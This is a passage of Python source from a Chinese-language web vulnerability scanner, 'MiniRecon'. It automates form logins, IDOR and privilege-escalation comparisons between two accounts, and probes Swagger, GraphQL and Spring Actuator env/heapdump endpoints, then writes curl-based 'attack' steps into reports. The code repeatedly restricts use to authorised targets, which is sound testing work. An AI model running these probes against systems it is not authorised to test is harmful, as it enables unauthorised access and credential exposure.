                             "title": "WHOIS 归属", "detail": whois_line})

    _audit_safe(findings, "信息泄露", leak_scan, target.url, timeout)
    _audit_safe(findings, "开放重定向", open_redirect_scan, target.url, timeout)
    _audit_safe(findings, "CORS", cors_check, target.url, timeout)
    if deep:
        _audit_safe(findings, "目录探测", dir_bruteforce, target.url, min(6.0, timeout))
        _audit_safe(findings, "XSS 检测", xss_scan, target.url, timeout)
        _audit_safe(findings, "SQL 注入", sqli_scan, target.url, timeout, True)

    deduped, seen, clean = [], set(), []
    for item in findings:
        key = (item.get("type"), item.get("title"), item.get("detail"))
        if key in seen:
            continue
        seen.add(key)
        if item.get("type", "").endswith("-none") or item.get("type") == "banner-empty":
            clean.append(item)
            continue
        deduped.append(item)
    findings = sorted(deduped, key=lambda item: SEVERITY_ORDER.get(item.get("severity", "info"), 9))

    counts = {level: len([item for item in findings if item.get("severity") == level])
              for level in ("high", "medium", "low", "info")}
    plan, plan_seen = [], set()
    for item in findings:
        entry = _audit_attack(item, target)
        if not entry:
            continue
        key = (entry["kind"], entry["how"])
        if key in plan_seen:
            continue
        plan_seen.add(key)
        plan.append(entry)
    actionable = [entry for entry in plan if entry["can"].startswith("可以")]

    summary = (
        f"高 {counts['high']} · 中 {counts['medium']} · 低 {counts['low']} · 信息 {counts['info']}"
        f"；可直接复现 {len(actionable)} 项"
    )
    text = _audit_text(target, info, findings, plan, clean)
    _timeline_add("汇总", len(findings), time.time())
    return {"target": target.url, "info": info, "findings": findings, "plan": plan,
            "summary": summary, "text": text, "timeline": _AUDIT_TIMELINE}


def _audit_text(target: "Target", info: dict, findings: list, plan: list,
                clean: list | None = None) -> str:
    lines = [
        f"MiniRecon 一键体检  {target.url}",
        "",
        "== 目标画像 ==",
        f"地址      {info.get('ip') or '-'}" + (f"   （PTR {info['ptr']}）" if info.get("ptr") else ""),
        f"HTTP      {info.get('status')}  {info.get('elapsed_ms')} ms  {info.get('bytes')} bytes",
        f"标题      {info.get('title') or '-'}",
        f"Server    {info.get('headers', {}).get('Server', '-')}",
    ]
    if info.get("hints"):
        lines.append(f"技术线索  {', '.join(info['hints'])}")
    if info.get("open_ports"):
        ports = ", ".join(f"{item['port']}({item['service']})" for item in info["open_ports"])
        lines.append(f"开放端口  {ports}")
    if info.get("headers"):
        lines.append("响应头    " + "；".join(f"{k}: {v[:80]}" for k, v in list(info["headers"].items())[:8]))
    if info.get("whois"):
        lines.append(f"WHOIS     {info['whois']}")
    if info.get("cert"):
        lines.append("证书      " + "；".join(f"{k}: {v}" for k, v in info["cert"].items()))
    if info.get("missing_headers"):
        lines.append(f"缺失头    {', '.join(info['missing_headers'])}")
    lines += ["", "== 发现（按级别） =="]
    if not findings:
        lines.append("没有发现明确问题；这不等于安全，见下方「未覆盖」。")
    for item in findings:
        lines.append(f"[{SEVERITY_LABEL.get(item.get('severity'), item.get('severity'))}] "
                     f"{item.get('title')} — {str(item.get('detail', ''))[:200]}")
    lines += ["", "== 可能攻击手段 / 能否复现 =="]
    if not plan:
        lines.append("没有可直接映射的攻击项；以「发现」里的加固建议为主。")
    for entry in plan:
        lines.append(f"· {entry['technique']}")
        lines.append(f"  能否复现：{entry['can']}")
        lines.append(f"  操作：{entry['how']}")
    if clean:
        lines += ["", "== 已查无问题 =="]
        lines += [f"· {item.get('title')} — {item.get('detail')}" for item in clean]
    lines += ["", "== 当前工具覆盖不到的部分 =="]
    lines += [f"· {item}" for item in AUDIT_COVERAGE]
    lines += ["", "提示：只对自有或已获书面授权的目标做检测；检测结果需人工复核，不要直接当结论。"]
    return "\n".join(lines)


def cmd_audit(args) -> None:
    target = parse_target(args.url)
    ensure_scope(target, args.authorized, args.yes, "一键体检")
    step(f"一键体检 {target.url}")
    ports = parse_ports(args.ports) if args.ports else None
    result = audit_target(target.url, timeout=args.timeout, ports=ports,
                          deep=not args.no_deep, do_whois=not args.no_whois)
    if getattr(args, "plugins", False):
        extra = []
        for spec in load_plugins().values():
            if spec.get("group") == "web":
                extra.extend(plugin_run(spec, target, timeout=args.timeout))
        if extra:
            result["findings"] = sorted(
                list(result["findings"]) + extra,
                key=lambda item: SEVERITY_ORDER.get(item.get("severity", "info"), 9))
            counts = {level: len([item for item in result["findings"]
                                  if item.get("severity") == level])
                      for level in ("high", "medium", "low", "info")}
            result["summary"] = (f"高 {counts['high']} · 中 {counts['medium']} · "
                                 f"低 {counts['low']} · 信息 {counts['info']}；"
                                 f"自动检出 {len(result['findings'])} 项（含 {len(extra)} 项插件命中）")
            result["text"] = _audit_text(target, result["info"], result["findings"],
                                         result.get("plan") or [],
                                         result.get("clean") or [])
    if args.json:
        print(json.dumps(result, ensure_ascii=False, indent=2))
    else:
        _out(result["text"])
    saved = save_report("audit", target.url, result["findings"],
                        {"summary": result["summary"], "info": result["info"],
                         "timeline": result.get("timeline") or []})
    ok(f"报告已保存：{saved}")


# ---------------------------------------------------------------- 工作流 flow

_FLOW_LOGIN_HINTS = ("登录", "登陆", "login", "sign in", "signin", "请先登录", "unauthorized")


def _parse_header_list(items: list | None) -> dict:
    headers = {}
    for raw in items or []:
        if not raw:
            continue
        if ":" in raw:
            key, value = raw.split(":", 1)
            headers[key.strip()] = value.strip()
    return headers


def _parse_ids(spec: str) -> list:
    ids = []
    try:
        for chunk in str(spec or "").replace(" ", "").split(","):
            if not chunk:
                continue
            if "-" in chunk:
                left, right = chunk.split("-", 1)
                ids.extend(range(int(left), int(right) + 1))
            else:
                ids.append(int(chunk))
    except ValueError:
        return []
    return ids[:10]


def _account_pair(raw: str) -> tuple[str, str]:
    if not raw:
        return "", ""
    if ":" not in raw:
        raise SystemExit(f"账号格式应为 user:pass：{raw}")
    return raw.split(":", 1)


def login_cookie(login_url: str, username: str, password: str,
                 timeout: float = 10.0) -> tuple[str, dict]:
    """表单登录，返回 Cookie 头和诊断信息；失败返回空串。"""
    page = http_request(login_url, timeout=timeout)
    if not page.ok:
        return "", {"error": page.error or f"HTTP {page.status}"}
    action, method = login_url, "POST"
    fields: dict = {}
    user_field = pass_field = ""
    form = re.search(r"<form[^>]*>.*?</form>", page.body or "", re.I | re.S)
    if form:
        block = form.group(0)
        action_match = re.search(r'action=["\']([^"\']*)["\']', block, re.I)
        if action_match and action_match.group(1):
            action = urllib.parse.urljoin(login_url, action_match.group(1))
        method_match = re.search(r'method=["\'](\w+)["\']', block, re.I)
        if method_match:
            method = method_match.group(1).upper()
        for inp in re.findall(r"<input[^>]*>", block, re.I):
            name = re.search(r'name=["\']([^"\']*)["\']', inp)
            if not name:
                continue
            key = name.group(1)
            type_match = re.search(r'type=["\']([^"\']*)["\']', inp)
            value_match = re.search(r'value=["\']([^"\']*)["\']', inp)
            fields[key] = value_match.group(1) if value_match else ""
            kind = (type_match.group(1) if type_match else "text").lower()
            if kind == "password" and not pass_field:
                pass_field = key
            elif kind in ("text", "email", "tel") and not user_field and re.search(
                    r"user|account|email|login|phone|name", key, re.I):
                user_field = key
    if not pass_field:
        pass_field = "password"
    if not user_field:
        user_field = "username"
    fields[user_field] = username
    fields[pass_field] = password
    if method == "GET":
        sep = "&" if "?" in action else "?"
        target_url = action + sep + urllib.parse.urlencode(fields)
        payload = None
    else:
        target_url = action
        payload = urllib.parse.urlencode(fields).encode("utf-8")

    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.ProxyHandler({}),
        urllib.request.HTTPSHandler(context=_SSL_CTX),
        urllib.request.HTTPCookieProcessor(jar),
    )
    request = urllib.request.Request(
        target_url, data=payload,
        headers={"User-Agent": UA, "Content-Type": "application/x-www-form-urlencoded"},
        method=method if method != "GET" else "GET",
    )
    try:
        with opener.open(request, timeout=timeout) as response:
            body = response.read(200_000).decode("utf-8", "replace")
            status = response.status
    except urllib.error.HTTPError as exc:
        body = exc.read(200_000).decode("utf-8", "replace") if exc.fp else ""
        status = exc.code
    except Exception as exc:  # noqa: BLE001
        return "", {"error": str(exc)}
    cookie = "; ".join(f"{item.name}={item.value}" for item in jar)
    return cookie, {"status": status, "title": _page_title(body) or "",
                    "fields": f"{user_field}/{pass_field}", "cookie_names": [c.name for c in jar]}


def _looks_login(result: "HttpResult") -> bool:
    if not result.ok:
        return True
    if result.status in (401, 403):
        return True
    if result.status in (301, 302, 303, 307, 308):
        return bool(re.search(r"login|signin|auth|登录",
                              str(result.headers.get("Location", "")), re.I))
    if result.status != 200:
        return False
    title = _page_title(result.body or "").lower()
    return any(hint in title for hint in ("登录", "login", "sign in", "signin"))


def _body_signature(result: "HttpResult") -> tuple:
    text = re.sub(r"\s+", " ", result.body or "")[:8000]
    return (result.status, len(result.body or ""),
            hashlib.sha1(text.encode("utf-8", "replace")).hexdigest())


def _anon_request(url: str, timeout: float, method: str = "GET",
                  data: bytes | None = None, headers: dict | None = None) -> "HttpResult":
    saved = getattr(_TLS, "headers", None)
    _TLS.headers = None
    try:
        return http_request(url, method=method, data=data, timeout=timeout,
                            extra_headers=headers)
    finally:
        _TLS.headers = saved


def _finding(kind: str, severity: str, title: str, detail: str = "", **meta) -> dict:
    item = {"type": kind, "severity": severity, "title": title, "detail": detail}
    item.update({key: value for key, value in meta.items() if value not in (None, "", [])})
    return item


def _same_origin(base: str, candidate: str) -> bool:
    try:
        return urllib.parse.urlparse(candidate).netloc == urllib.parse.urlparse(base).netloc
    except Exception:  # noqa: BLE001
        return False


def flow_authz(template: str, ids: list, session_a: str, session_b: str,
               user_a: str, timeout: float) -> list:
    findings = []
    if not template or "{id}" not in template or not ids:
        return findings
    for resource_id in ids:
        url = template.replace("{id}", str(resource_id))
        result_a = http_request(url, cookie=session_a, timeout=timeout)
        if not result_a.ok or _looks_login(result_a):
            continue
        result_n = _anon_request(url, timeout)
        if result_n.ok and result_n.status == 200 and not _looks_login(result_n):
            findings.append(_finding(
                "authz-noauth", "high", "接口未鉴权即可访问",
                f"{url} 匿名返回 200（{len(result_n.body)}B），无需登录",
                url=url, id=resource_id))
            continue
        if not session_b:
            continue
        result_b = http_request(url, cookie=session_b, timeout=timeout)
        if not (result_b.ok and result_b.status == 200) or _looks_login(result_b):
            continue
        if user_a and user_a.lower() in (result_b.body or "").lower() and session_b != session_a:
            findings.append(_finding(
                "authz-idor", "medium", "疑似水平越权（B 能看到 A 的数据）",
                f"{url} 用 B 会话访问，响应里出现 A 的用户名 {user_a}（{len(result_b.body)}B）",
                url=url, id=resource_id, owner=user_a))
        elif _body_signature(result_a)[2] == _body_signature(result_b)[2]:
            findings.append(_finding(
                "authz-same", "low", "两个账号返回完全相同内容",
                f"{url} A/B 响应一致；可能是公共资源，也可能是没做归属校验",
                url=url, id=resource_id))
    return findings


def flow_vertical(base_url: str, admin_paths: str, session_b: str, timeout: float) -> list:
    findings = []
    if not admin_paths:
        return findings
    for path in [chunk.strip() for chunk in admin_paths.split(",") if chunk.strip()][:6]:
        url = urllib.parse.urljoin(base_url, path)
        result_b = http_request(url, cookie=session_b, timeout=timeout)
        if not (result_b.ok and result_b.status == 200) or _looks_login(result_b):
            continue
        result_n = _anon_request(url, timeout)
        anon_open = result_n.ok and result_n.status == 200 and not _looks_login(result_n)
        if anon_open:
            findings.append(_finding(
                "authz-admin-open", "high", "后台路径无需登录即可访问",
                f"{url} 匿名返回 200（{len(result_n.body)}B）",
                url=url, path=path))
        else:
            findings.append(_finding(
                "authz-vertical", "medium", "疑似垂直越权（低权会话可进后台）",
                f"{url} 低权会话返回 200，匿名被拒；需人工确认权限矩阵",
                url=url, path=path))
    return findings


def flow_api(base_url: str, session_cookie: str, page_body: str, timeout: float) -> list:
    findings = []
    checks = (
        ("swagger", "/swagger.json"), ("swagger", "/v3/api-docs"),
        ("swagger", "/v2/api-docs"), ("swagger", "/openapi.json"),
        ("graphql", "/graphql"),
        ("actuator", "/actuator/env"), ("actuator", "/actuator/heapdump"),
        ("actuator", "/actuator/mappings"),
        ("meta", "/robots.txt"), ("meta", "/sitemap.xml"),
    )
    for kind, path in checks:
        url = urllib.parse.urljoin(base_url, path)
        target_url = url
        if kind == "graphql":
            query = urllib.parse.urlencode({"query": "{__schema{types{name kind}}}"})
            target_url = url + ("&" if "?" in url else "?") + query
        result = http_request(target_url, cookie=session_cookie, timeout=timeout)
        if not result.ok or result.status != 200:
            continue
        body = result.body or ""
        if kind == "swagger" and '"paths"' in body:
            try:
                doc = json.loads(body)
                count = len(doc.get("paths") or {})
            except Exception:  # noqa: BLE001
                count = "未知"
            findings.append(_finding(
                "api-openapi", "medium", "接口文档暴露（Swagger/OpenAPI）",
                f"{url} 暴露 {count} 个接口，匿名可读", url=url, endpoints=str(count)))
        elif kind == "graphql" and '"__schema"' in body:
            findings.append(_finding(
                "api-graphql", "medium", "GraphQL introspection 开启",
                f"{url} 可读 schema，检查是否有敏感 mutation/未鉴权查询", url=url))
        elif kind == "actuator" and path.endswith("/env") and "propertySources" in body:
            findings.append(_finding(
                "api-actuator-env", "high", "Actuator env 暴露",
                f"{url} 返回 propertySources，可能含密钥/连接串", url=url))
        elif kind == "actuator" and path.endswith("/heapdump") and len(body) > 0:
            findings.append(_finding(
                "api-actuator-heapdump", "high", "Actuator heapdump 可下载",
                f"{url} 返回 {len(body)}B 堆转储（可能含内存里的凭据）", url=url))
        elif kind == "actuator" and path.endswith("/mappings") and '"mappings"' in body:
            findings.append(_finding(
                "api-actuator-mappings", "medium", "Actuator mappings 暴露",
                f"{url} 泄露路由与处理类", url=url))
        elif kind == "meta" and path == "/robots.txt" and body.strip():
            first = " | ".join(line.strip() for line in body.splitlines()[:6] if line.strip())
            findings.append(_finding("meta-robots", "info", "robots.txt 可读",
                                     first[:300], url=url))

    # JS 里抽接口路径（页面内联 + 同源脚本）
    texts = [page_body or ""]
    for src in re.findall(r'<script[^>]+src=["\']([^"\']+)', page_body or "", re.I)[:8]:
        js_url = urllib.parse.urljoin(base_url, src)
        if not _same_origin(base_url, js_url):
            continue
        js = http_request(js_url, cookie=session_cookie, timeout=timeout)
        if js.ok and js.status == 200:
            texts.append(js.body or "")
    endpoints: list = []
    for text in texts:
        for match in re.findall(r'["\'](/(?:api|rest|v[0-9]|graphql)[^"\']{0,90})["\']', text):
            if match not in endpoints:
                endpoints.append(match)
    if endpoints:
        findings.append(_finding(
            "js-endpoints", "info", f"JS 中发现 {len(endpoints)} 个接口路径",
            ", ".join(endpoints[:8]), endpoints=endpoints[:30], url=base_url))
    return findings


def flow_logic(base_url: str, page_body: str, session_cookie: str, timeout: float) -> list:
    findings = []
    risky = re.compile(r"price|amount|total|fee|role|admin|discount|coupon|points|balance", re.I)
    hidden = []
    for tag in re.findall(r"<input[^>]+>", page_body or "", re.I):
        if not re.search(r'type=["\']hidden["\']', tag, re.I):
            continue
        name = re.search(r'name=["\']([^"\']+)["\']', tag)
        if name and risky.search(name.group(1)):
            hidden.append(name.group(1))
    if hidden:
        findings.append(_finding(
            "logic-hidden", "medium", "客户端隐藏字段（价格/角色类）",
            "页面隐藏字段：" + ", ".join(hidden[:10]) + "；服务端是否校验需在测试环境手工改值验证",
            fields=hidden[:10], url=base_url))

    options = http_request(base_url, method="OPTIONS", cookie=session_cookie, timeout=timeout)
    if options.ok and options.status in (200, 204) and options.headers.get("Allow"):
        findings.append(_finding("logic-methods", "info", "允许的 HTTP 方法",
                                 f"OPTIONS Allow: {options.headers.get('Allow')}", url=base_url))
    trace = http_request(base_url, method="TRACE", cookie=session_cookie, timeout=timeout)
    if trace.ok and trace.status == 200 and "TRACE" in (trace.body or ""):
        findings.append(_finding("logic-trace", "low", "TRACE 方法开启",
                                 "服务器回显了 TRACE 请求，考虑关闭", url=base_url))

    parsed = urllib.parse.urlparse(base_url)
    if parsed.query:
        params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
        if params:
            key = next(iter(params))
            polluted = base_url + "&" + urllib.parse.urlencode({key: params[key][0] + "x"})
            dup = http_request(polluted, cookie=session_cookie, timeout=timeout)
            plain = http_request(base_url, cookie=session_cookie, timeout=timeout)
            if dup.ok and plain.ok and dup.status != plain.status:
                findings.append(_finding(
                    "logic-dup-param", "info", "重复参数导致状态变化",
                    f"{key} 重复提交后 {plain.status} → {dup.status}，需人工确认解析差异", url=polluted))
    return findings


def flow_versions(page_body: str, headers: dict) -> list:
    findings = []
    body = page_body or ""

    def version_of(pattern: str) -> tuple:
        match = re.search(pattern, body, re.I)
        return tuple(int(part) for part in match.group(1).split(".")) if match else ()

    jquery = version_of(r"jquery[-./ ]?v?(\d+\.\d+(?:\.\d+)?)")
    if jquery and jquery < (3, 5, 0):
        findings.append(_finding(
            "outdated-jquery", "low", "过时组件线索：jQuery",
            f"页面引用 jQuery {'.'.join(map(str, jquery))}（<3.5），需人工核对 CVE 与可达性",
            component=f"jquery {'.'.join(map(str, jquery))}"))
    bootstrap = version_of(r"bootstrap[-./ ]?v?(\d+\.\d+(?:\.\d+)?)")
    if bootstrap and bootstrap < (3, 4, 1):
        findings.append(_finding(
            "outdated-bootstrap", "low", "过时组件线索：Bootstrap",
            f"页面引用 Bootstrap {'.'.join(map(str, bootstrap))}（<3.4.1），需人工核对 CVE",
            component=f"bootstrap {'.'.join(map(str, bootstrap))}"))
    if re.search(r'ng-version=["\']1\.', body, re.I) or re.search(r"angular(?:\.min)?\.js[^\n]{0,40}?v?1\.", body, re.I):
        findings.append(_finding("outdated-angular", "low", "过时组件线索：AngularJS 1.x",
                                 "AngularJS 1.x 已停止维护，需人工核对使用面", component="angular 1.x"))
    server = headers.get("Server", "") if headers else ""
    if server:
        findings.append(_finding("component-server", "info", "Server 版本线索",
                                 f"{server}（核对是否有已知 CVE）", component=server))
    return findings


def _flow_manual(info: dict, findings: list) -> list:
    steps: list[str] = []
    if info.get("auth") != "session":
        steps.append("补登录态：控制台填「登录地址 + 账号 A/B」，或命令行 --login + --account-a/--account-b；"
                     "不登录只能测匿名面")
    mapping = {
        "authz-idor": "手工复核水平越权：A 登录打开 URL，换 B 打开同一 URL，确认 B 能看到 A 的数据并截图",
        "authz-same": "确认 A/B 同响应是不是公共资源；若应隔离，就是越权",
        "authz-noauth": "确认该接口是否应公开；若不应，补登录校验",
        "authz-vertical": "用低权账号与匿名分别访问后台路径，确认权限矩阵",
        "authz-admin-open": "确认后台是否应公网暴露；若是，补鉴权与访问控制",
        "api-openapi": "逐个确认文档里的写接口（POST/PUT/DELETE）是否鉴权；只读探测，不要直接改数据",
        "api-graphql": "确认 introspection 是否应关闭；schema 里找敏感 mutation",
        "api-actuator-env": "确认 env 是否含真实密钥；截图留证，不要保存敏感值",
        "api-actuator-heapdump": "确认 heapdump 是否可下载；不要下载完整文件，记录响应头即可",
        "api-actuator-mappings": "看 mappings 里的内部接口，挑未鉴权的做人工复核",
        "js-endpoints": "把 JS 里的接口按鉴权分组，重点测「匿名/低权能直接拿数据」的 GET 接口",
        "logic-hidden": "在测试环境把 hidden 的 price/role 改成异常值，确认服务端是否重算；生产别做",
        "logic-dup-param": "用重复参数测解析差异（HPP），结合业务判断影响",
        "logic-trace": "确认 TRACE 是否需要关闭",
        "outdated-jquery": "按版本查 NVD，确认是否有可达的已知利用链",
        "outdated-bootstrap": "按版本查 NVD，确认是否有可达的已知利用链",
        "outdated-angular": "确认 AngularJS 1.x 的使用面与已知漏洞",
    }
    seen = set()
    for item in findings:
        text = mapping.get(item.get("type", ""))
        if text and text not in seen:
            seen.add(text)
            steps.append(text)
    for item in findings:
        if item.get("severity") in ("high", "medium") and item.get("type") in (
                "sqli-error", "sqli-boolean", "xss-reflect", "open-redirect", "cors-reflect", "leak-private-key"):
            steps.append(f"对「{item.get('title')}」补危害证据：{item.get('url') or item.get('target') or ''} 的复现请求/响应截图")
    steps.append("报告收尾：补授权范围、归属证明、复现步骤、危害论证、修复建议，按平台模板提交")
    steps.append("修复后重跑本工作流做回归，只认「旧问题消失、新问题没增加」")
    return steps


def _flow_report_md(result: dict) -> str:
    info = result["info"]
    lines = [
        "# MiniRecon 工作流报告", "",
        f"- 目标：{result['target']}",
        f"- 生成时间：{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
        f"- 工具：MiniRecon {VERSION}",
        "- 授权信息（提交前补全）：项目名 / 授权域名、IP 段 / 时间窗 / 批准备注",
        "",
        "## 一、目标画像", "",
        f"- 地址：{info.get('ip') or '-'}" + (f"（PTR {info.get('ptr')}）" if info.get("ptr") else ""),
        f"- HTTP：{info.get('status')} / {info.get('elapsed_ms')} ms / {info.get('bytes')} bytes",
        f"- 标题：{info.get('title') or '-'}",
        f"- Server：{info.get('headers', {}).get('Server', '-')}",
        f"- 登录态：{'已登录（会话）' if info.get('auth') == 'session' else '匿名'}",
    ]
    if info.get("open_ports"):
        lines.append("- 开放端口：" + ", ".join(str(item["port"]) for item in info["open_ports"]))
    if info.get("missing_headers"):
        lines.append("- 缺失安全头：" + ", ".join(info["missing_headers"]))
    lines += ["", "## 二、自动发现", "", f"> {result['summary']}", ""]
    if not result["findings"]:
        lines.append("没有发现明确问题；不等于安全，见覆盖边界。")
    for item in result["findings"]:
        lines.append(f"- **[{SEVERITY_LABEL.get(item.get('severity'), item.get('severity'))}] "
                     f"{item.get('title')}** — {str(item.get('detail', ''))[:240]}")
    lines += ["", "## 三、待你手工确认（按顺序做）", ""]
    for index, step in enumerate(result["manual"], 1):
        lines.append(f"{index}. {step}")
    lines += ["", "## 三、可能攻击手段（能否复现）", ""]
    if not result.get("plan"):
        lines.append("没有自动翻译出的攻击路径；按发现手工判断。")
    for item in result.get("plan", []):
        lines.append(f"- **{item.get('technique') or item.get('kind')}** — {item.get('can')}；{item.get('how')}")
    lines += ["", "## 四、覆盖边界", ""]
    for item in AUDIT_COVERAGE:
        lines.append(f"- {item}")
    lines += ["", "## 五、元信息", "", f"- 命令：`{result.get('command', '')}`",
              "- JSON：同目录同名 .json", ""]
    return "\n".join(lines)


def _flow_text(result: dict) -> str:
    info = result["info"]
    lines = [
        f"MiniRecon 工作流  {result['target']}",
        f"{result['summary']}",
        "",
        "== 目标画像 ==",
        f"地址      {info.get('ip') or '-'}" + (f"   （PTR {info.get('ptr')}）" if info.get("ptr") else ""),
        f"HTTP      {info.get('status')}  {info.get('elapsed_ms')} ms  {info.get('bytes')} bytes",
        f"标题      {info.get('title') or '-'}",
        f"登录态    {'已登录（会话）' if info.get('auth') == 'session' else '匿名（未提供账号/Cookie）'}",
    ]
    if info.get("open_ports"):
        lines.append("开放端口  " + ", ".join(f"{item['port']}({item['service']})" for item in info["open_ports"]))
    lines += ["", "== 自动发现 =="]
    if not result["findings"]:
        lines.append("没有发现明确问题；不等于安全，看下面的手工清单。")
    for item in result["findings"]:
        lines.append(f"[{SEVERITY_LABEL.get(item.get('severity'), item.get('severity'))}] "
                     f"{item.get('title')} — {str(item.get('detail', ''))[:180]}")
    lines += ["", "== 可能攻击手段 =="]
    if not result.get("plan"):
        lines.append("没有自动翻译出的攻击路径；按发现手工判断。")
    for item in result.get("plan", [])[:14]:
        lines.append(f"- {item.get('technique') or item.get('kind')}：{item.get('can')} — {str(item.get('how', ''))[:140]}")
    lines += ["", "== 待你手工（只需要做这些） =="]
    lines += [f"{index}. {step}" for index, step in enumerate(result["manual"], 1)]
    if result.get("report_path"):
        lines += ["", f"报告草稿：{result['report_path']}"]
    lines += ["", "提示：只对自有或已获书面授权的目标做检测；自动发现需人工复核后再下结论。"]
    return "\n".join(lines)


def _flow_save(result: dict) -> Path:
    REPORT_DIR.mkdir(parents=True, exist_ok=True)
    stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
    base = REPORT_DIR / f"{stamp}-flow"
    payload = {key: result[key] for key in ("target", "info", "findings", "plan", "summary",
                                            "manual", "command") if key in result}
    base.with_suffix(".json").write_text(
        json.dumps(payload, ensure_ascii=False, indent=2), encoding="utf-8")
    base.with_suffix(".md").write_text(result["report"], encoding="utf-8")
    return base.with_suffix(".md")


def _flow_attack(finding: dict, target: "Target") -> dict | None:
    kind = finding.get("type", "")
    url = finding.get("url") or target.url
    if kind == "authz-idor":
        return {"kind": kind, "technique": "水平越权（IDOR）：看到/操作别人的数据",
                "can": "可以复现（B 会话已能读到 A 的数据，需补截图证据）",
                "how": f'curl -H "Cookie: <A 的 Cookie>" "{url}" 与 -H "Cookie: <B 的 Cookie>" 各一次，对比响应并截图'}
    if kind in ("authz-noauth", "authz-admin-open"):
        return {"kind": kind, "technique": "未鉴权访问：不登录就能拿到页面/数据",
                "can": "可以复现（匿名 200）",
                "how": f'无痕窗口或 curl 直接访问 "{url}"（不带 Cookie），截图状态码与内容'}
    if kind == "authz-vertical":
        return {"kind": kind, "technique": "垂直越权：低权账号进入高权功能",
                "can": "部分（低权会话 200，需人工确认权限矩阵）",
                "how": f'低权账号打开 "{url}"，对照匿名/管理员视图确认能做什么'}
    if kind == "authz-same":
        return {"kind": kind, "technique": "资源可能未做归属校验",
                "can": "部分（A/B 响应一致，可能是公共资源）",
                "how": f'换一个明确属于 A 的 id 再用 B 访问 "{url}"，确认数据边界'}
    if kind == "api-openapi":
        return {"kind": kind, "technique": "接口文档暴露：拿到完整接口清单",
                "can": "可以查看（只读文档；能否利用看接口鉴权）",
                "how": f'打开 "{url}"，按 paths 挑写接口逐个手工验鉴权；只做只读测试'}
    if kind == "api-graphql":
        return {"kind": kind, "technique": "GraphQL introspection：拿到 schema 与 mutation",
                "can": "可以查看（只读 schema；能否利用看 mutation 鉴权）",
                "how": f'"{url}?query={{__schema{{types{{name kind}}}}}}"；再找敏感 mutation 手工验证'}
    if kind == "api-actuator-env":
        return {"kind": kind, "technique": "Actuator env：可能泄露密钥/连接串",
                "can": "可以查看（只读）；实际危害看值是否为真凭据",
                "how": f'curl -i "{url}"；只记录字段名与是否脱敏，不要把密钥贴进报告'}
    if kind == "api-actuator-heapdump":
        return {"kind": kind, "technique": "堆转储可下载：可能从内存提取凭据",
                "can": "可以查看（下载入口存在；实际提取需人工）",
                "how": f'curl -I "{url}" 记录响应头与大小；不要在生产下载完整文件'}
    if kind == "api-actuator-mappings":
        return {"kind": kind, "technique": "Actuator mappings：泄露内部路由",
                "can": "可以查看（只读）",
                "how": f'curl "{url}"，挑未鉴权的内部接口手工复核'}
    if kind == "js-endpoints":
        return {"kind": kind, "technique": "前端 JS 泄露接口清单",
                "can": "部分（接口清单已拿到，需逐个验鉴权）",
                "how": "把接口按匿名/低权/高权分组，先测匿名能直接拿数据的 GET"}
    if kind == "logic-hidden":
        fields = ", ".join(finding.get("fields") or []) or "price/role"
        return {"kind": kind, "technique": "客户端可控字段（价格/角色）",
                "can": "部分（需在测试环境改值验证服务端是否重算）",
                "how": f'在测试环境把隐藏字段（{fields}）改成异常值提交；生产别做'}
    if kind == "meta-robots":
        return {"kind": kind, "technique": "robots.txt 泄露路径",
                "can": "部分（信息项，需逐个访问确认）",
                "how": f'按 Disallow 的路径逐个打开 "{url}"，看是否有敏感页面'}
    if kind.startswith("outdated-"):
        return {"kind": kind, "technique": f"过时组件线索（{finding.get('component') or kind}）",
                "can": "部分（版本线索，需人工核对具体 CVE 与可达性）",
                "how": "按组件版本查 NVD，确认漏洞是否真的可达"}
    if kind == "component-server":
        return {"kind": kind, "technique": "Server 版本线索",
                "can": "部分（版本暴露，需人工核对 CVE）",
                "how": "按 Server 版本查 NVD；再决定是否值得深挖"}
    return None


def flow_target(url: str, timeout: float = 8.0, ports: list | None = None,
                deep: bool = True, do_whois: bool = True,
                cookie: str = "", cookie_b: str = "",
                login_url: str = "", account_a: str = "", account_b: str = "",
                template: str = "", ids: str = "", admin_paths: str = "",
                headers: dict | None = None, command: str = "") -> dict:
    target = parse_target(url)
    session_headers = dict(headers or {})
    user_a = user_b = ""
    login_meta: dict = {}

    if login_url and account_a:
        user_a, pass_a = _account_pair(account_a)
        got, meta = login_cookie(login_url, user_a, pass_a, timeout)
        login_meta["a"] = meta
        if got:
            cookie = got
        elif cookie:
            login_meta["a"]["note"] = "登录未拿到 Cookie，沿用 --cookie"
    if login_url and account_b:
        user_b, pass_b = _account_pair(account_b)
        got_b, meta_b = login_cookie(login_url, user_b, pass_b, timeout)
        login_meta["b"] = meta_b
        if got_b:
            cookie_b = got_b
    if cookie:
        session_headers["Cookie"] = cookie

    saved_headers = getattr(_TLS, "headers", None)
    _TLS.headers = session_headers or None
    try:
        audit = audit_target(target.url, timeout=timeout, ports=ports,
                             deep=deep, do_whois=do_whois)
        info = dict(audit["info"])
        info["auth"] = "session" if cookie else "anonymous"
        info["login"] = login_meta
        findings = list(audit["findings"])

        page = http_request(target.url, timeout=timeout)
        if page.ok:
            body = page.body or ""
            if login_url and account_a:
                meta_a = login_meta.get("a") or {}
                if cookie:
                    names = ", ".join(meta_a.get("cookie_names") or []) or "已提供"
                    findings.append(_finding(
                        "auth-login", "info", "已建立登录会话",
                        f"登录 {login_url} 成功，Cookie 字段：{names}；"
                        "登录态是否真的有效，要靠受保护接口/越权对比来确认", login=login_url))
            links = []
            for href in re.findall(r'href=["\']([^"\']+)["\']', body)[:80]:
                full = urllib.parse.urljoin(target.url, href)
                parsed_link = urllib.parse.urlparse(full)
                if (full not in links and _same_origin(target.url, full)
                        and parsed_link.path not in ("", "/")):
                    links.append(full)
            for full in links[:8]:
                try:
                    findings.extend(leak_scan(full, timeout=min(timeout, 6.0)))
                except Exception:  # noqa: BLE001
                    pass
            findings.extend(flow_logic(target.url, body, cookie, timeout))
            findings.extend(flow_versions(body, page.headers))
            findings.extend(flow_api(target.url, cookie, body, timeout))
        if template and ids:
            findings.extend(flow_authz(template, _parse_ids(ids), cookie, cookie_b,
                                       user_a, timeout))
        findings.extend(flow_vertical(target.url, admin_paths, cookie_b or cookie, timeout))

        deduped, seen = [], set()
        for item in findings:
            key = (item.get("type"), item.get("title"), item.get("detail"))
            if key in seen:
                continue
            seen.add(key)
            deduped.append(item)
